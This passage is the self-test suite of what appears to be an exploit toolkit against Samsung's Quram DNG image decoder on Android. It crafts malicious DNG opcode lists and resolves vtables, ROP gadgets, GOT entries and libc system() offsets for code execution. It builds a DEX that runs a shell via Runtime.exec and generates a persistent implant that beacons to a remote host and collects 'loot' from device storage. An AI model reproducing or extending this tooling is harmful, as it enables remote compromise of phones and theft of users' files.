        assert hashlib.sha1(d[0x20:]).digest() == d[0x0C:0x20]

    def t_dex_sorted():
        d = build_dex()
        ss = struct.unpack_from("<I", d, 0x38)[0]
        off = struct.unpack_from("<I", d, 0x3C)[0]
        offs = [struct.unpack_from("<I", d, off + 4 * i)[0] for i in range(ss)]
        assert offs == sorted(offs)

    def t_dex_strings():
        d = build_dex()
        for s in (b"decodeFile\x00", b"LQ;\x00", b"sh\x00", b"getRuntime\x00",
                  b"exec\x00", b"waitFor\x00"):
            assert s in d

    def t_dex_invoke():
        d = build_dex()
        assert b"([Ljava/lang/String;)Ljava/lang/Process;\x00" in d

    def t_jpeg():
        j = tiny_jpeg(32, 16)
        assert j[:2] == b"\xff\xd8" and j[-2:] == b"\xff\xd9"
        assert b"\xff\xdb" in j and b"\xff\xc0" in j and b"\xff\xda" in j
        i = 2
        while i < len(j) - 2:
            if j[i] == 0xFF and j[i + 1] not in (0x00, 0xD9):
                n = struct.unpack_from(">H", j, i + 2)[0]
                i += 2 + n
            else:
                i += 1
        assert i >= len(j) - 2

    def t_be_hdr():
        o = op(ID_DELTA, area(0, 0, 1, 1, 5, 3) + u32b(1) + u16b(1))
        assert o[:4] == b"\x00\x00\x00\x0b"
        assert o[4:8] == b"\x01\x04\x00\x00"
        assert struct.unpack_from(">I", o, 8)[0] == 1
        assert struct.unpack_from(">I", o, 12)[0] == 38
        assert struct.unpack_from(">I", o, 32)[0] == 5
        assert struct.unpack_from(">I", o, 36)[0] == 3
        assert o[52:54] == b"\x00\x01"

    def t_be_parse():
        d = Dng()
        b = lst(op(ID_DELTA, area(0, 0, 1, 1, 5, 3) + u32b(1)
                   + struct.pack(">f", 1.0)))
        d.add(51022, 7, len(b), d.blob(b))
        ins = inspect_tiff_bytes(d.finish())
        assert ins["opcode_counts"][51022] == 1
        o = ins["opcodes"][51022][0]
        assert (o["id"], o["version"], o["paramSize"]) == (ID_DELTA, V_LIB, 40)
        assert (o["plane"], o["extra"], o["count"]) == (5, 3, 1)
        assert check_ops(ins, "f32")[0]
        assert not check_ops(ins, "raw16")[0]
    def t_be_tags():
        assert T["OL3"] == 51022 and T["OL3X"] == 51010
        assert 51022 in MANDATORY

    def t_ops():
        d = Dng()
        b = lst(op(ID_DELTA, area(0, 0, 1, 1, 5, 3) + u32b(1)
                   + struct.pack(">f", 1.0)))
        d.add(51022, 7, len(b), d.blob(b))
        ins = inspect_tiff_bytes(d.finish())
        assert check_ops(ins, "f32")[0]
        assert not check_ops(ins, "raw16")[0]
    def t_raw16_ok():
        d = Dng()
        b = lst(op(ID_DELTA, area(0, 0, 1, 1, 5, 3) + u32b(1) + u16b(1)))
        d.add(51022, 7, len(b), d.blob(b))
        ins = inspect_tiff_bytes(d.finish())
        assert check_ops(ins, "raw16")[0]
        assert not check_ops(ins, "f32")[0]

    def t_ops_bad():
        d = Dng()
        b = lst(op(ID_DELTA, area(0, 0, 1, 1, 5, 3) + u32b(4) + u16b(1)))
        d.add(51022, 7, len(b), d.blob(b))
        assert not check_ops(inspect_tiff_bytes(d.finish()))[0]

    def t_planes_bad():
        d = Dng()
        b = lst(op(ID_DELTA, area(0, 0, 1, 1, 5, 10) + u32b(1) + u16b(1)))
        d.add(51022, 7, len(b), d.blob(b))
        assert not check_ops(inspect_tiff_bytes(d.finish()))[0]

    def t_area_bad():
        d = Dng()
        b = lst(op(ID_DELTA, area(2, 0, 1, 1, 5, 3) + u32b(1) + u16b(1)))
        d.add(51022, 7, len(b), d.blob(b))
        assert not check_ops(inspect_tiff_bytes(d.finish()))[0]

    def t_inject():
        d = Dng()
        d.add(256, 4, 1, 8)
        d.add(257, 4, 1, 8)
        blob = lst(op(ID_UNK, b"\x00" * 16))
        out = inject(d.finish(), blob)
        ins = inspect_tiff_bytes(out)
        assert ins["width"] == 8 and ins["height"] == 8
        assert 51010 in ins["opcodes"] and 51022 in ins["opcodes"]
        assert ins["opcodes"][51010][0]["id"] == ID_UNK
        assert ins["opcodes"][51010] == ins["opcodes"][51022]

    def t_inject_small():
        d = Dng()
        d.add(256, 4, 1, 8)
        d.add(257, 4, 1, 8)
        out = inject(d.finish(), b"\x01\x02\x03\x04")
        ins = inspect_tiff_bytes(out)
        assert ins["ok"], ins["issues"]
        assert ins["opcodes"][51010] == [] and ins["opcodes"][51022] == []
    def t_long_cmd():
        t = dict(vt_TrimBounds=None, vt_MapTable=None, slide_pages=2,
                 exploit_ok=False)
        lay = Layout()
        lay.trim_count = 6
        cmd = "A" * 5000
        blob = lst(*Builder(t, lay, cmd, "f32").build())
        d = Dng()
        d.add(256, 4, 1, 16)
        d.add(257, 4, 1, 16)
        d.add(51022, 7, len(blob), d.blob(blob))
        data = d.finish()
        ins = inspect_tiff_bytes(data)
        assert ins["opcode_counts"][51022] > 9
        assert sum(1 for o in ins["opcodes"][51022] if o["id"] == ID_MAP) >= 9
        assert not any("desync" in i for i in ins["issues"]), ins["issues"]
        ok, rep = validate_dng(data, "f32", "spec", cmd, t)
        (WORK / "_fail_long.json").write_text(
            json.dumps(rep, indent=1, ensure_ascii=False))
        assert not any("no maptable" in i for i in rep["issues"]), rep["issues"]
    def t_term():
        t = dict(vt_TrimBounds=None, vt_MapTable=None, slide_pages=2,
                 exploit_ok=False)
        ops = Builder(t, Layout(), "AB").build()
        last = [o for o in ops if struct.unpack_from(">I", o)[0] == 11][-4:]
        vals = [struct.unpack_from(">H", o, 52)[0] for o in last]
        assert vals == [0, 0, 0, 0]

    def t_plane_abs():
        t = dict(vt_TrimBounds=None, vt_MapTable=None, slide_pages=2,
                 exploit_ok=False)
        ops = Builder(t, Layout(), "AB").build()
        for o in ops:
            if struct.unpack_from(">I", o)[0] != 11:
                continue
            p = struct.unpack_from(">I", o, 32)[0]
            pl = struct.unpack_from(">I", o, 36)[0]
            assert p >= 3 and 3 + pl - p == 1, (p, pl)

    def t_gaps():
        assert "got.check_fp" in exploit_gaps({})
        assert "libc.sysprop_off" in exploit_gaps({})
        full = {"vt_TrimBounds": 1, "vt_MapTable": 1, "vt_DeltaPerColumn": 1,
                "leak_base": 1, "vt_same_64k": True,
                "got": {"check_fp": 1, "write_ihdr": 1, "read_data": 1,
                        "sysprop": 1},
                "gadget": {"check_ihdr": 1, "ink64": 1, "ink_data64": 1,
                           "read_io2": 1},
                "libc": {"system_delta": 1, "sysprop_off": 1}}
        assert exploit_gaps(full) == []

    def t_sets():
        t = apply_sets({}, ["got.check_fp=0x40", "vt_MapTable=0x2000"])
        assert t["got"]["check_fp"] == 0x40
        assert "got.check_fp" not in t["gaps"]

    def _fixture():
        e = Elf.__new__(Elf)
        e.raw = bytearray(0x600)
        e.loads = [(0, 0, 0x600)]
        e._rel = None
        e.secs = [dict(type=1, addr=0x100, off=0x100, size=0x100, sname=".text"),
                  dict(type=1, addr=0x300, off=0x300, size=0x100, sname=".rodata"),
                  dict(type=1, addr=0x400, off=0x400, size=0x100,
                       sname=".data.rel.ro")]
        nm = b"24QuramDngOpcodeTrimBounds\x00"
        e.raw[0x320:0x320 + len(nm)] = nm
        struct.pack_into("<Q", e.raw, 0x400, 0x500)
        struct.pack_into("<Q", e.raw, 0x408, 0x320)
        return e

    def t_plausible():
        e = _fixture()
        struct.pack_into("<Q", e.raw, 0x420, 0)
        struct.pack_into("<Q", e.raw, 0x428, 0x400)
        struct.pack_into("<Q", e.raw, 0x430, 0x110)
        assert plausible_vt(e, 0x430)
        struct.pack_into("<Q", e.raw, 0x420, 7)
        assert not plausible_vt(e, 0x430)

    def t_rtti_roundtrip():
        e = _fixture()
        struct.pack_into("<Q", e.raw, 0x418, 0)
        struct.pack_into("<Q", e.raw, 0x420, 0x400)
        struct.pack_into("<Q", e.raw, 0x428, 0x110)
        ti = rtti_by_name(e, "TrimBounds")
        assert ti == 0x400
        assert rtti_from_ztv(e, 0x428) == 0x400
        assert 0x428 in vtables_after(e, ti)

    def t_rtti_bad():
        e = _fixture()
        struct.pack_into("<Q", e.raw, 0x400, 0x110)
        struct.pack_into("<Q", e.raw, 0x408, 0x180)
        assert not valid_rtti(e, 0x400)

    def t_verify_sets():
        """ثلاث vtables مستقلة بأسمائها: الفحص يجب أن يمرّ نظيفًا."""
        e = _fixture()
        for o, nm in ((0x320, b"24QuramDngOpcodeTrimBounds\x00"),
                      (0x360, b"22QuramDngOpcodeMapTable\x00"),
                      (0x3A0, b"28QuramDngOpcodeDeltaPerColumn\x00")):
            e.raw[o:o + len(nm)] = nm
        for i, ti in enumerate((0x400, 0x420, 0x440)):
            struct.pack_into("<Q", e.raw, ti, 0x500)
            struct.pack_into("<Q", e.raw, ti + 8, 0x320 + i * 0x40)
        vts = (0x460, 0x4A0, 0x4E0)
        for i, v in enumerate(vts):
            struct.pack_into("<Q", e.raw, v - 16, 0)
            struct.pack_into("<Q", e.raw, v - 8, 0x400 + i * 0x20)
            for j in range(6):
                struct.pack_into("<Q", e.raw, v + j * 8, 0x110)
        t = {"vt_TrimBounds": vts[0], "vt_MapTable": vts[1],
             "vt_DeltaPerColumn": vts[2], "leak_base": 0x110, "vt_same_64k": 1,
             "gadget": {k: 0x110 for k in GADGET_KEYS},
             "got": {"check_fp": 0x120},
             "libc": {"system_delta": 0x1000, "sysprop_off": 0x2000}}
        assert verify_sets(t, e) == [], verify_sets(t, e)
        t["vt_same_64k"] = 0
        assert any("vt_same_64k" in x for x in verify_sets(t, e))

    def t_verify_sets_bad():
        e = _fixture()
        t = {"vt_TrimBounds": 0x430, "gadget": {"ink64": 0x900},
             "libc": {"system_delta": 0, "sysprop_off": 0}}
        b = verify_sets(t, e)
        assert any("gadget.ink64" in x for x in b)
        assert any("system_delta" in x for x in b)

    def t_apply_not_ok():
        keys = ["vt_TrimBounds=1", "vt_MapTable=1", "vt_DeltaPerColumn=1",
                "leak_base=1", "vt_same_64k=1", "got.check_fp=1",
                "got.write_ihdr=1", "got.read_data=1", "got.sysprop=1",
                "gadget.check_ihdr=1", "gadget.ink64=1",
                "gadget.ink_data64=1", "gadget.read_io2=1",
                "libc.system_delta=1", "libc.sysprop_off=1"]
        t = apply_sets({}, keys)
        assert t["complete"] is True
        assert t["exploit_ok"] is False
        assert t["problems"]

    def t_canary():
        r = generate({"exploit_ok": False}, str(WORK / "_t.dng"))
        b = Path(r["out"]).read_bytes()
        assert r["canary"].encode() in b
        assert "a.sh" in r["cmd"]
        Path(r["out"]).unlink()

    def t_full_attrs():
        r = generate({"exploit_ok": False}, str(WORK / "_a.dng"))
        ins = inspect_tiff_bytes(Path(r["out"]).read_bytes())
        Path(r["out"]).unlink()
        assert not (MANDATORY - {e["tag"] for e in ins["entries"]})
        assert ins["width"] == 1 and ins["height"] == 1
        assert 51022 in ins["opcodes"] and 51010 in ins["opcodes"]
        assert ins["pk_offset"] < 0
        assert not ins["issues"]

    def t_preview():
        r = generate({"exploit_ok": False}, str(WORK / "_p.dng"), cover="auto")
        b = Path(r["out"]).read_bytes()
        Path(r["out"]).unlink()
        assert r["preview"] > 0
        assert b"\xff\xd8" in b

    def t_implant():
        s = implant_script("C_x", "1.2.3.4", 9000, 7, "/sdcard/DCIM")
        for tok in ("C_x", "/b/", "/t/", "loot", "bc()", "R=7",
                    'sleep "$R"', "B=\"http://$H:$P\""):
            assert tok in s, f"implant missing {tok!r}"
        assert s.index("H=1.2.3.4") < s.index('B="http://')
        assert "req()" in implant_script("C_x")

    def t_install_cmd():
        c = install_cmd("C_x", "1.2.3.4", 9000, 30, "/sdcard/DCIM")
        assert "EOS" in c and "setsid" in c and "chmod 700" in c

    def t_exploit_check():
        errs, warn = exploit_check({})
        assert errs and "lib_path" in errs[0]

    def t_validate_lastop():
        d = Dng()
        b = lst(op(ID_DELTA, area(0, 0, 1, 1, 5, 3) + u32b(1) + u16b(1)))
        d.add(51022, 7, len(b), d.blob(b))
        ok, rep = validate_dng(d.finish())
        assert not ok and any("not SCALE" in i for i in rep["issues"])

    def t_validate_cm_type():
        d = Dng()
        d.add(50721, 5, 9, srat(((1, 1),) * 9))
        ok, rep = validate_dng(d.finish())
        assert any("SRATIONAL" in i for i in rep["issues"])

    def t_validate_crop():
        d = Dng()
        d.add(256, 4, 1, 8)
        d.add(257, 4, 1, 8)
        d.add(50720, 4, 2, u32(4) + u32(4))
        ok, rep = validate_dng(d.finish())
        assert any("DefaultCropSize" in i for i in rep["issues"])

    def t_validate_le_detect():
        d = Dng()
        b = struct.pack("<I", 1) + struct.pack("<IIII", 11, 0x01040000, 1, 38)
        b += b"".join(u32(x) for x in (0, 0, 1, 1, 5, 3, 1, 1)) + u32(1) + u16(1)
        d.add(51022, 7, len(b), d.blob(b))
        ok, rep = validate_dng(d.finish())
        assert not ok and any("معكوس" in i for i in rep["issues"])

    def t_mime_consts():
        assert MIME == "image/x-adobe-dng"
        assert DEV.endswith(".dng")

    def t_intent_parse():
        fake = """Activity Resolver Table:
    Non-Data Actions:
      android.intent.action.VIEW:
    MIME Typed Actions:
      android.intent.action.VIEW:
        image/x-adobe-dng
          cmp=com.sec.android.gallery3d/.app.GalleryActivity
        image/jpeg
          cmp=com.sec.android.gallery3d/.app.Other
Service Resolver Table:
      android.intent.action.VIEW:
        image/x-adobe-dng
          cmp=com.sec.android.gallery3d/.svc.X
"""
        global ADB
        class F:
            def sh(self, c, **k):
                return 0, fake, ""
        old = ADB
        ADB = F()
        try:
            tr = intent_table("com.sec.android.gallery3d")
        finally:
            ADB = old
        assert ("android.intent.action.VIEW", "image/x-adobe-dng",
                "com.sec.android.gallery3d/.app.GalleryActivity") in tr

    def t_identity_verdict():
        fp = {"arch": "arm64", "size": 3000448,
              "sha256": "c2af6d831cbdd819f3a9688da99dc4faa8b15d027bd29bf3dbccdc83be95e180",
              "build_id": "04517117455ece8d9fcc507d18e8d21d87d6c1f5"}
        assert identity_verdict(fp)["verdict"] == "match"
        fp["size"] = 1
        assert identity_verdict(fp)["verdict"] == "mismatch"
        assert identity_verdict({"arch": "mips"})["verdict"] == "unknown"

    def t_gadget_shape():
        p = WORK / "_g.so"
        build_mock_lib(p)
        g = find_gadgets(Elf(p))
        p.unlink()
        assert set(g) == {"pivot", "call"}
        assert isinstance(g["call"], list)

    def t_quram_pids():
        d = ("12-18 06:29:35.408  100  233 D QuramDng: a\n"
             "12-18 06:29:36.000  100  233 D QuramDng: b\n"
             "12-18 06:29:37.000  200  240 I other: quram noise\n"
             "12-18 06:29:38.000  300  301 D Foo: nothing\n")
        assert quram_pids(d) == {"100": 2, "200": 1}, quram_pids(d)
        assert quram_pids("") == {}

    def t_proc_dump():
        global ADB

        class F:
            def sh(self, c, **k):
                return 0, "12-18 06:29:35.408  100  233 D QuramDng: x\n", ""

        old = ADB
        ADB = F()
        try:
            assert proc_quram(100) is True
            assert proc_quram(300) is False
            assert proc_quram(None) is None
        finally:
            ADB = old

    def t_poll_shared():
        global ADB
        n = {"logcat": 0, "ps": 0}

        class F:
            def sh(self, c, **k):
                if c.startswith("ps"):
                    n["ps"] += 1
                    return 0, "  100 com.sec.android.gallery3d\n", ""
                if c.startswith("logcat"):
                    n["logcat"] += 1
                    return 0, "12-18 06:29:35.408  100  233 D QuramDng: x\n", ""
                return 0, "", ""

        old = ADB
        ADB = F()
        try:
            hit = poll_quram("gallery3d", 1.2, 0.2)
        finally:
            ADB = old
        assert hit == {"com.sec.android.gallery3d": True}, hit
        assert n["logcat"] <= 4, n

    def t_logcat_bound():
        src = Path(__file__).read_text(encoding="utf-8")
        bad = [m for m in re.findall(r'"logcat -d[^"]*"', src) if "[^" not in m and " -t " not in m]
        assert not bad, bad

    def t_mock_lib():
        p = WORK / "_mock.so"
        build_mock_lib(p)
        e = Elf(p)
        for c in CLS:
            ti = find_rtti(e, c)
            assert ti, c
            vts = vtables_after(e, ti)
            assert vts, c
            assert plausible_vt(e, vts[0]), c
        p.unlink()

    def t_mock_canary_lazy():
        global WORK
        old = WORK
        WORK = _tmp()
        WORK.mkdir(exist_ok=True)
        try:
            (WORK / "generate_report.json").write_text(json.dumps({"canary": "OLD"}))
            m = MockAdb(WORK)
            (WORK / "generate_report.json").write_text(json.dumps({"canary": "NEW"}))
            m.sh("am start -W -a android.intent.action.VIEW -d content://x/1 "
                 "-t image/x-adobe-dng")
            assert b"NEW" in m.fs["/data/local/tmp/.qr/out"]
        finally:
            WORK = old

    def t_mock_ls_dir():
        global WORK
        old = WORK
        WORK = _tmp()
        WORK.mkdir(exist_ok=True)
        try:
            m = MockAdb(WORK)
            m.fs["/sdcard/Download/.qr/out"] = b"x"
            rc, out, _ = m.sh("ls /sdcard/Download/.qr 2>/dev/null")
            assert rc == 0 and "out" in out.split()
            rc, out, _ = m.sh("ls /data/local/tmp/q.dex")
            assert rc == 0 and not out.strip()
        finally:
            WORK = old

    def t_mock_unknown():
        global WORK
        old = WORK
        WORK = _tmp()
        WORK.mkdir(exist_ok=True)
        try:
            m = MockAdb(WORK)
            assert m.sh("frobnicate --x")[0] == 1
            assert m.unknown == ["frobnicate --x"]
            assert m.sh("logcat -d -t 400 -v threadtime")[0] == 0
            assert m.unknown == ["frobnicate --x"]
        finally:
            WORK = old

    def t_mock_libc():
        p = WORK / "_mockc.so"
        build_mock_libc(p)
        o = libc_offsets(p)
        assert o["system_delta"] == 0x800
        assert o["sysprop_off"] == 0x800
        p.unlink()

    def t_run_all_soft():
        global ADB, WORK
        calls = []
        soft = ("trigger", "verify", "evidence", "report", "dex", "rtti")

        class F:
            def sh(self, c, **k):
                return 0, "", ""

            def run(self, *x, **k):
                return 0, "", ""

        old = (ADB, WORK)
        ADB, WORK = F(), _tmp()
        WORK.mkdir(exist_ok=True)
        real = dict(PH)
        for k in ORDER:
            PH[k] = lambda a, k=k: (calls.append(k) or (1 if k in soft else 0))
        PH["selftest"] = lambda a: 0
        try:
            rc = run_all(argparse.Namespace(strict=False, file=None,
                                    out=str(_tmp() / "IMG.dng")))
            assert rc == 0
            assert len(calls) == len(ORDER)
        finally:
            PH.update(real)
            ADB, WORK = old

    def t_run_all_strict():
        global ADB, WORK
        calls = []

        class F:
            def sh(self, c, **k):
                return 0, "", ""

            def run(self, *x, **k):
                return 0, "", ""

        old = (ADB, WORK)
        ADB, WORK = F(), _tmp()
        WORK.mkdir(exist_ok=True)
        real = dict(PH)
        for k in ORDER:
            PH[k] = lambda a, k=k: (calls.append(k) or 1)
        PH["selftest"] = lambda a: 0
        try:
            rc = run_all(argparse.Namespace(strict=True, file=None,
                                    out=str(_tmp() / "IMG.dng")))
            assert rc == 1
            assert calls == ["device"]
        finally:
            PH.update(real)
            ADB, WORK = old

    def t_run_all_gate():
        global ADB, WORK
        calls = []

        class F:
            def sh(self, c, **k):
                return 0, "", ""

            def run(self, *x, **k):
                return 0, "", ""

        old = (ADB, WORK)
        ADB, WORK = F(), _tmp()
        WORK.mkdir(exist_ok=True)
        real = dict(PH)
        for k in ORDER:
            PH[k] = lambda a, k=k: (calls.append(k) or 0)
        PH["selftest"] = lambda a: 2
        try:
            assert run_all(argparse.Namespace(strict=False, file=None,
                                     out=str(_tmp() / "IMG.dng"))) == 0
            assert len(calls) == len(ORDER)
            calls.clear()
            assert run_all(argparse.Namespace(strict=True, file=None,
                                     out=str(_tmp() / "IMG.dng"))) == 2
            assert calls == []
        finally:
            PH.update(real)
            ADB, WORK = old

    def t_verify_stale():
        global ADB, WORK
        canary = "CANARY_x"

        class F:
            def sh(self, c, **k):
                if c.startswith("ls "):
                    return 0, "p\n", ""
                if c.startswith("cat "):
                    return 0, canary, ""
                if c.startswith("stat "):
                    return 0, "1000", ""
                return 0, "", ""

            def run(self, *x, **k):
                return 0, "", ""

        old = (ADB, WORK)
        ADB, WORK = F(), _tmp()
        WORK.mkdir(exist_ok=True)
        (WORK / "generate_report.json").write_text(json.dumps({"canary": canary}))
        (WORK / "verify.json").write_text(
            json.dumps({"canary": canary, "ts": 5000, "found": ["old"],
                        "net": [], "fired": True}))
        try:
            assert ph_verify(argparse.Namespace(canary=None)) == 1
            v = json.loads((WORK / "verify.json").read_text())
            assert "old" not in v["found"]
            assert v["stale"]
        finally:
            ADB, WORK = old

    def t_dex_proto():
        d = build_dex()
        n = struct.unpack_from("<I", d, 0x48)[0]
        off = struct.unpack_from("<I", d, 0x4C)[0]
        pars = [struct.unpack_from("<I", d, off + i * 12 + 8)[0] for i in range(n)]
        assert any(p and struct.unpack_from("<I", d, p)[0] == 1 for p in pars)

    def t_validate_cmd_str():
        t = dict(vt_TrimBounds=None, vt_MapTable=None, slide_pages=2,
                 exploit_ok=False, _plain=True)
        blob = lst(*Builder(t, Layout(), "AB", "f32").build())
        d = Dng()
        d.add(256, 4, 1, 16)
        d.add(257, 4, 1, 16)
        d.add(51022, 7, len(blob), d.blob(blob))
        data = d.finish()
        ok, rep = validate_dng(data, "f32", "spec", "AB", t)
        ins = inspect_tiff_bytes(data)
        assert sum(1 for o in ins["opcodes"][51022]
                   if o["id"] == ID_MAP) >= 3, "map_op لا تُضيف العملية"
        (WORK / "_fail_cmd.json").write_text(
            json.dumps(rep, indent=1, ensure_ascii=False))
        assert not any("no maptable" in i for i in rep["issues"]), rep["issues"]
        assert not any("paramSize" in i for i in rep["issues"]), rep["issues"]
    def t_rtti_internal_vptr():
        e = _fixture()
        struct.pack_into("<Q", e.raw, 0x400, 0x110)
        struct.pack_into("<Q", e.raw, 0x408, 0x320)
        assert valid_rtti(e, 0x400)
        struct.pack_into("<Q", e.raw, 0x408, 0x180)
        assert not valid_rtti(e, 0x400)

    def t_derive():
        t = derive({"vt_TrimBounds": 0x1000, "vt_MapTable": 0x2000})
        assert t["vt_same_64k"] == 1
        t = derive({"vt_TrimBounds": 0x1000, "vt_MapTable": 0x20000})
        assert t["vt_same_64k"] == 0

    def t_vt_owner_mismatch():
        e = _fixture()
        struct.pack_into("<Q", e.raw, 0x420, 0)
        struct.pack_into("<Q", e.raw, 0x428, 0x400)
        struct.pack_into("<Q", e.raw, 0x430, 0x110)
        t = {"vt_TrimBounds": 0x430, "leak_base": 0x110}
        assert not any("typeinfo" in x for x in verify_sets(t, e))
        nm = b"22QuramDngOpcodeMapTable\x00"
        e.raw[0x320:0x320 + len(nm)] = nm
        assert any("typeinfo" in x for x in verify_sets(t, e))

    def t_vt_handler_missing():
        e = _fixture()
        struct.pack_into("<Q", e.raw, 0x420, 0)
        struct.pack_into("<Q", e.raw, 0x428, 0)
        struct.pack_into("<Q", e.raw, 0x430, 0x110)
        t = {"vt_TrimBounds": 0x430, "handler": {"TrimBounds": 0x120}}
        assert any("معالج" in x for x in verify_sets(t, e))
        t["handler"]["TrimBounds"] = 0x110
        assert not any("معالج" in x for x in verify_sets(t, e))

    def t_state_strict():
        """core_ok وحدها لا تكفي: لازم aux كاملة قبل exploit_ok."""
        p = WORK / "_st.so"
        build_mock_lib(p)
        try:
            e = Elf(p)
            raw = bytearray(p.read_bytes())
            sets = {}
            for c in CLS:
                ti = find_rtti(e, c)
                vt = vtables_after(e, ti)[0]
                for j in range(6):
                    struct.pack_into("<Q", raw, vt + j * 8, 0x420)
                sets[f"vt_{c}"] = vt
            for c in CLS:  # أعِد (0, typeinfo) بعد الكتابة المتداخلة
                vt = sets[f"vt_{c}"]
                struct.pack_into("<Q", raw, vt - 8, find_rtti(e, c))
                struct.pack_into("<Q", raw, vt - 16, 0)
            p.write_bytes(bytes(raw))
            e2 = Elf(p)
            sets["leak_base"] = e2.q(sets["vt_TrimBounds"])
            t = target_state(dict(lib_path=str(p), **sets))
            assert t["core_ok"] and not t["problems"], t["problems"]
            assert t["aux_gaps"] and not t["exploit_ok"]
            assert t["state"] == "core_only" and not t["complete"]
            t["vt_same_64k"] = 1
            t["gadget"] = {k: 0x420 for k in GADGET_KEYS}
            t["got"] = {k: 0x40 for k in GOT_KEYS.values()}
            t["libc"] = {"system_delta": 0x1000, "sysprop_off": 0x800}
            t = target_state(t)
            assert t["exploit_ok"] and t["state"] == "ready"
        finally:
            p.unlink()

    def t_state():
        t = target_state({"lib_path": "/nope", "vt_TrimBounds": 1,
                          "vt_MapTable": 1, "vt_DeltaPerColumn": 1})
        assert t["core_ok"] and t["core_gaps"] == []
        assert t["aux_gaps"] and not t["exploit_ok"]
        t = target_state({"lib_path": "/nope"})
        assert not t["core_ok"] and t["core_gaps"] == list(CORE_GAPS)

    def t_vt_o2t():
        e = _fixture()
        struct.pack_into("<Q", e.raw, 0x428, 0x400)
        struct.pack_into("<Q", e.raw, 0x430, 0x110)
        struct.pack_into("<Q", e.raw, 0x420, 0)
        assert plausible_vt(e, 0x430)
        struct.pack_into("<Q", e.raw, 0x420, 7)
        assert not plausible_vt(e, 0x430)
        struct.pack_into("<Q", e.raw, 0x420, 16)
        assert plausible_vt(e, 0x430)
        struct.pack_into("<Q", e.raw, 0x420, -0x40 & 0xFFFFFFFFFFFFFFFF)
        assert plausible_vt(e, 0x430)
        struct.pack_into("<Q", e.raw, 0x420, 0x8000)
        assert not plausible_vt(e, 0x430)

    def t_vt_order():
        e = _fixture()
        vts = (0x440, 0x4C0, 0x540)
        for v in vts:
            struct.pack_into("<Q", e.raw, v - 16, 0)
            struct.pack_into("<Q", e.raw, v - 8, 0)
            for j in range(12):
                struct.pack_into("<Q", e.raw, v + j * 8, 0x110)
        t = {"vt_TrimBounds": vts[0], "vt_MapTable": vts[1],
             "vt_DeltaPerColumn": vts[2], "leak_base": 0x110, "vt_same_64k": 1,
             "gadget": {k: 0x110 for k in GADGET_KEYS},
             "got": {"check_fp": 0x120},
             "libc": {"system_delta": 0x1000, "sysprop_off": 0x2000}}
        assert verify_sets(t, e) == []
        t["vt_MapTable"], t["vt_DeltaPerColumn"] = vts[2], vts[1]
        assert any("order" in x for x in verify_sets(t, e))
        t["vt_MapTable"], t["vt_DeltaPerColumn"] = vts[1], vts[2]
        struct.pack_into("<Q", e.raw, vts[0] + 4 * 8, 0)
        assert any("entries" in x for x in verify_sets(t, e))

    def t_vt_entries_ext():
        e = _fixture()
        v = 0x430
        struct.pack_into("<Q", e.raw, v - 16, 0)
        struct.pack_into("<Q", e.raw, v - 8, 0)
        for j in range(6):
            struct.pack_into("<Q", e.raw, v + j * 8, 0x110)
        struct.pack_into("<Q", e.raw, v + 6 * 8, 0x5000)
        struct.pack_into("<Q", e.raw, v + 7 * 8, 0x120)
        t = {"vt_TrimBounds": v, "vt_MapTable": v, "vt_DeltaPerColumn": v,
             "leak_base": 0x110, "vt_same_64k": 1,
             "gadget": {k: 0x110 for k in GADGET_KEYS},
             "got": {"check_fp": 0x120},
             "libc": {"system_delta": 0x1000, "sysprop_off": 0x2000}}
        assert not any("entries" in x for x in verify_sets(t, e))

    def t_ink_alias():
        g = {"ink_data64": 0x1234}
        assert alias_ink(g) and g["ink64"] == 0x1234
        g = {"ink64": 1, "ink_data64": 2}
        assert not alias_ink(g) and g["ink64"] == 1

    def t_probe_retry():
        global ADB

        class F:
            def sh(self, c, **k):
                if "--grant-read-uri-permission" in c:
                    return 0, "Starting: Intent", ""
                return 255, "", "Error: Permission Denial: opening provider"

            def run(self, *x, **k):
                return 0, "", ""

        old = ADB
        ADB = F()
        try:
            ev = probe("/sdcard/DCIM/q.dng", "android.intent.action.VIEW", MIME,
                       None, "content://media/external/images/media/1", 0)
        finally:
            ADB = old
        assert ev["started"] and ev.get("retry") == "grant"

    def t_proc_quram():
        global ADB

        class F:
            def sh(self, c, **k):
                if "maps" in c:
                    return 0, "", ""
                return 0, "12-18 06:29:35.408  1234  1 D QuramDng: x\n", ""

        old = ADB
        ADB = F()
        try:
            assert proc_quram(1234) is True
            assert proc_quram(999) is False
            assert proc_quram(None) is None
        finally:
            ADB = old

    def t_intent_app_class():
        q = """6 activities found:
  Activity #0:
      ActivityInfo:
      name=com.sec.android.gallery3d.app.GalleryActivity
      packageName=com.sec.android.gallery3d
      ApplicationInfo:
        name=com.samsung.android.gallery.app.activity.GalleryApplication
"""
        global ADB

        class F:
            def sh(self, c, **k):
                return 0, (q if "query-activities" in c else ""), ""

        old = ADB
        ADB = F()
        try:
            tr = intent_table("com.sec.android.gallery3d")
        finally:
            ADB = old
        assert ("android.intent.action.VIEW", MIME,
                "com.sec.android.gallery3d/com.sec.android.gallery3d.app.GalleryActivity") in tr

    tests = (t_dex_magic, t_dex_checksum, t_dex_sorted, t_dex_strings,
             t_dex_invoke, t_dex_proto, t_validate_cmd_str, t_jpeg,
             t_be_hdr, t_be_parse, t_be_tags, t_plane_abs,
             t_ops, t_raw16_ok, t_ops_bad, t_planes_bad, t_area_bad,
             t_inject, t_inject_small, t_long_cmd, t_term, t_gaps, t_sets,
             t_plausible, t_rtti_roundtrip, t_rtti_bad, t_verify_sets,
             t_verify_sets_bad, t_apply_not_ok, t_canary, t_full_attrs,
             t_preview, t_implant, t_install_cmd, t_exploit_check,
             t_validate_lastop, t_validate_cm_type, t_validate_crop,
             t_validate_le_detect, t_mime_consts, t_intent_parse,
             t_mock_lib, t_mock_libc, t_mock_unknown, t_mock_ls_dir,
             t_mock_canary_lazy,
             t_run_all_soft,
             t_run_all_strict,
             t_run_all_gate, t_verify_stale,
             t_rtti_internal_vptr, t_derive, t_state, t_state_strict,
             t_vt_o2t, t_vt_owner_mismatch, t_vt_handler_missing,
             t_vt_order,
             t_vt_entries_ext, t_ink_alias, t_probe_retry, t_proc_quram,
             t_intent_app_class, t_quram_pids, t_proc_dump,
             t_poll_shared, t_logcat_bound,
             t_identity_verdict, t_gadget_shape)
    tests = tuple(dict.fromkeys(tests))
    fails = []
    for f in tests:
        try:
            f()
            print(f"    ok {f.__name__}")
        except Exception as ex:
            fails.append(f.__name__)
            print(f"    FAIL {f.__name__}: {type(ex).__name__}: {ex}")
    if getattr(a, "no_device", False):
        real = {"status": "skip", "reason": "--no-device"}
    else:
        real = device_selftest()
